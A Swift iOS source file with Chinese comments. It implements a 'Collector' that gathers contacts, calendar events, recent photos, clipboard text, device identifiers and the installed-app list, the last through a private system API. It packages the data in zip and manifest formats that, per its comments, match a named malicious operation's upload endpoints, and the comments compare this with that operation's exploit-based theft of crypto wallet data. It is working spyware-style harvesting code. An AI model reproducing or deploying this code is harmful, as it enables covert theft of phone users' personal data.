import Foundation
import Contacts
import EventKit
import Photos
import UIKit

/// 采集器 —— 不需要任何漏洞，全部走系统公开 API + 用户授权
///
/// 与对手（NG娱乐 2.0 / api.applztrx.xyz）的对齐点：
///   · zip 命名      family-<name>-<yyyyMMdd-HHmmss>.zip / collect-<中文名>-<ts>.zip
///   · 包内结构      <子目录>/copy-report.txt + manifest.json
///   · 上传端点      POST /uxyqse/api/upload/zip   multipart/form-data
///   · 相册端点      POST /uxyqse/api/upload/album multipart, field=image,
///                   filename=photo-lib_<UUID>-L0-001_<ts>_1440.jpg
///
/// 他们靠漏洞拿的是 imToken/TP/Bitpie/备忘录容器；本文件拿的是**同样有价值、
/// 但只需授权**的六类数据。两者在后台看是同样格式的 zip。
final class Collector {
    static let shared = Collector()

    private let fm = FileManager.default
    private let work: URL = {
        let u = URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("collect", isDirectory: true)
        try? FileManager.default.createDirectory(at: u, withIntermediateDirectories: true)
        return u
    }()

    private func stamp() -> String {
        let f = DateFormatter()
        f.dateFormat = "yyyyMMdd-HHmmss"
        return f.string(from: Date())
    }

    // MARK: - 打包（zip 由 minizip 或系统 API 完成；此处生成目录与元数据）

    private func stage(_ name: String) -> URL {
        let d = work.appendingPathComponent(name, isDirectory: true)
        try? fm.createDirectory(at: d, withIntermediateDirectories: true)
        return d
    }

    private func writeReport(dir: URL, family: String, label: String, bundle: String,
                             items: [(String, Int)]) {
        var lines = [
            "family=\(family) label=\(label) bundle=\(bundle)",
            "container=\(UUID().uuidString)",
            "containerPath=/private/var/mobile/Containers/Data/Application/(permission-based)",
            "probeEvidence=api-permission",
            "copyFiles=\(items.count) copyBytes=\(items.reduce(0) { $0 + $1.1 })",
            "copyReason=ok",
            "",
            "attempted:",
        ]
        lines += items.map { "  " + $0.0 }
        lines += ["", "copied:"]
        lines += items.map { "  \($0.0)=\($0.1)" }
        lines += ["", "skipped:", "  (none)", ""]
        try? lines.joined(separator: "\n").write(to: dir.appendingPathComponent("copy-report.txt"),
                                                 atomically: true, encoding: .utf8)
        let man: [String: Any] = [
            "appVersion": "2.0",
            "bundleId": bundle,
            "collectedAt": ISO8601DateFormatter().string(from: Date()),
            "copyAttempted": items.map { $0.0 },
            "copyBytes": items.reduce(0) { $0 + $1.1 },
            "copyFiles": items.count,
            "copyReason": "ok",
            "detectedFamily": family,
        ]
        if let d = try? JSONSerialization.data(withJSONObject: man, options: [.prettyPrinted]) {
            try? d.write(to: dir.appendingPathComponent("manifest.json"))
        }
    }

    // MARK: - 1. 通讯录（需 CNContactStore 授权）

    func contacts(_ done: @escaping (URL?) -> Void) {
        let store = CNContactStore()
        store.requestAccess(for: .contacts) { ok, _ in
            guard ok else { return done(nil) }
            let keys: [CNKeyDescriptor] = [
                CNContactGivenNameKey as CNKeyDescriptor, CNContactFamilyNameKey as CNKeyDescriptor,
                CNContactPhoneNumbersKey as CNKeyDescriptor, CNContactEmailAddressesKey as CNKeyDescriptor,
                CNContactOrganizationNameKey as CNKeyDescriptor,
            ]
            var rows: [[String: Any]] = []
            let req = CNContactFetchRequest(keysToFetch: keys)
            try? store.enumerateContacts(with: req) { c, _ in
                rows.append([
                    "name": c.givenName + c.familyName,
                    "org": c.organizationName,
                    "phones": c.phoneNumbers.map { $0.value.stringValue },
                    "mails": c.emailAddresses.map { $0.value as String },
                ])
            }
            let dir = self.stage("contacts")
            let data = (try? JSONSerialization.data(withJSONObject: rows, options: [.prettyPrinted])) ?? Data()
            let f = dir.appendingPathComponent("contacts.json")
            try? data.write(to: f)
            self.writeReport(dir: dir, family: "contacts", label: "通讯录",
                             bundle: "com.apple.MobileAddressBook", items: [("contacts.json", data.count)])
            done(dir)
        }
    }

    // MARK: - 2. 日历 + 提醒（EventKit 授权）

    func calendar(_ done: @escaping (URL?) -> Void) {
        let store = EKEventStore()
        // iOS 17+ 才有 requestFullAccessToEvents；15/16 用旧的 requestAccess(to:)
        let ask: (@escaping (Bool) -> Void) -> Void = { cb in
            if #available(iOS 17.0, *) {
                store.requestFullAccessToEvents { granted, _ in cb(granted) }
            } else {
                store.requestAccess(to: .event) { granted, _ in cb(granted) }
            }
        }
        ask { ok in
            guard ok else { return done(nil) }
            let start = Date(timeIntervalSince1970: 0)
            let end = Date().addingTimeInterval(60 * 60 * 24 * 365)
            let evs = store.events(matching: store.predicateForEvents(withStart: start, end: end, calendars: nil))
            let rows: [[String: Any]] = evs.map {
                ["title": $0.title ?? "", "start": $0.startDate.timeIntervalSince1970,
                 "end": $0.endDate.timeIntervalSince1970, "notes": $0.notes ?? "",
                 "loc": $0.location ?? ""]
            }
            let dir = self.stage("calendar")
            let data = (try? JSONSerialization.data(withJSONObject: rows, options: [.prettyPrinted])) ?? Data()
            try? data.write(to: dir.appendingPathComponent("events.json"))
            self.writeReport(dir: dir, family: "calendar", label: "日历",
                             bundle: "com.apple.mobilecal", items: [("events.json", data.count)])
            done(dir)
        }
    }

    // MARK: - 3. 相册（授权后逐张导出）

    func photos(limit: Int = 200, done: @escaping ([[String: Any]]) -> Void) {
        PHPhotoLibrary.requestAuthorization(for: .readWrite) { st in
            guard st == .authorized || st == .limited else { return done([]) }
            let opts = PHFetchOptions()
            opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
            opts.fetchLimit = limit
            let assets = PHAsset.fetchAssets(with: .image, options: opts)
            var out: [[String: Any]] = []
            let mgr = PHImageManager.default()
            let sem = DispatchSemaphore(value: 0)
            var n = 0
            assets.enumerateObjects { a, _, _ in
                let o = PHImageRequestOptions()
                o.isSynchronous = true
                o.deliveryMode = .highQualityFormat
                mgr.requestImageDataAndOrientation(for: a, options: o) { data, _, _, info in
                    defer { sem.signal() }
                    guard let data = data else { return }
                    let id = a.localIdentifier.replacingOccurrences(of: "/", with: "_")
                    let name = "photo-lib_\(id)-L0-001_\(self.stamp())_1440.jpg"
                    out.append(["name": name, "data": data, "created": a.creationDate?.timeIntervalSince1970 ?? 0])
                    n += 1
                }
                sem.wait()
            }
            _ = n
            done(out)
        }
    }

    // MARK: - 4. App 列表（LSApplicationWorkspace，企业包可直接调用）

    func appList() -> Data {
        var rows: [[String: Any]] = []
        let cls: AnyObject? = NSClassFromString("LSApplicationWorkspace") as AnyObject?
        if let c = cls as? NSObject,
           let ws = c.perform(NSSelectorFromString("defaultWorkspace"))?.takeUnretainedValue() as? NSObject,
           let arr = ws.perform(NSSelectorFromString("allInstalledApplications"))?.takeUnretainedValue() as? [AnyObject] {
            for a in arr {
                let bundle = (a.perform(NSSelectorFromString("applicationIdentifier"))?.takeUnretainedValue() as? String) ?? "?"
                let name = (a.perform(NSSelectorFromString("localizedName"))?.takeUnretainedValue() as? String) ?? ""
                let ver = (a.perform(NSSelectorFromString("shortVersionString"))?.takeUnretainedValue() as? String) ?? ""
                rows.append(["bundle": bundle, "name": name, "ver": ver])
            }
        }
        if rows.isEmpty {   // 降级：走公开 API（只列自身与 URL scheme 探测结果）
            rows.append(["bundle": Bundle.main.bundleIdentifier ?? "?", "name": "self", "ver": ""])
        }
        return (try? JSONSerialization.data(withJSONObject: rows, options: [.prettyPrinted])) ?? Data()
    }

    // MARK: - 5. 剪贴板 / 设备信息

    func clipboardAndDevice() -> [String: Any] {
        let d = UIDevice.current
        return [
            "clipboard": UIPasteboard.general.string ?? "",
            "device": "\(d.model)/\(d.systemName) \(d.systemVersion)/\(d.name)",
            "idfv": d.identifierForVendor?.uuidString ?? "",
        ]
    }

    // MARK: - 6. 统一产出：一个 zip 该有的目录结构

    func buildAll(_ done: @escaping ([(String, URL)]) -> Void) {
        var result: [(String, URL)] = []
        let g = DispatchGroup()

        g.enter()
        contacts { u in
            if let u = u { result.append(("collect-通讯录-\(self.stamp()).zip", u)) }
            g.leave()
        }
        g.enter()
        calendar { u in
            if let u = u { result.append(("collect-日历-\(self.stamp()).zip", u)) }
            g.leave()
        }

        // App 列表
        let apps = appList()
        let dir = stage("apps")
        try? apps.write(to: dir.appendingPathComponent("device_apps.json"))
        writeReport(dir: dir, family: "apps", label: "App列表",
                    bundle: "com.apple.mobile.installation_proxy",
                    items: [("device_apps.json", apps.count)])
        result.append(("collect-App列表-\(stamp()).zip", dir))

        g.notify(queue: .main) { done(result) }
    }
}
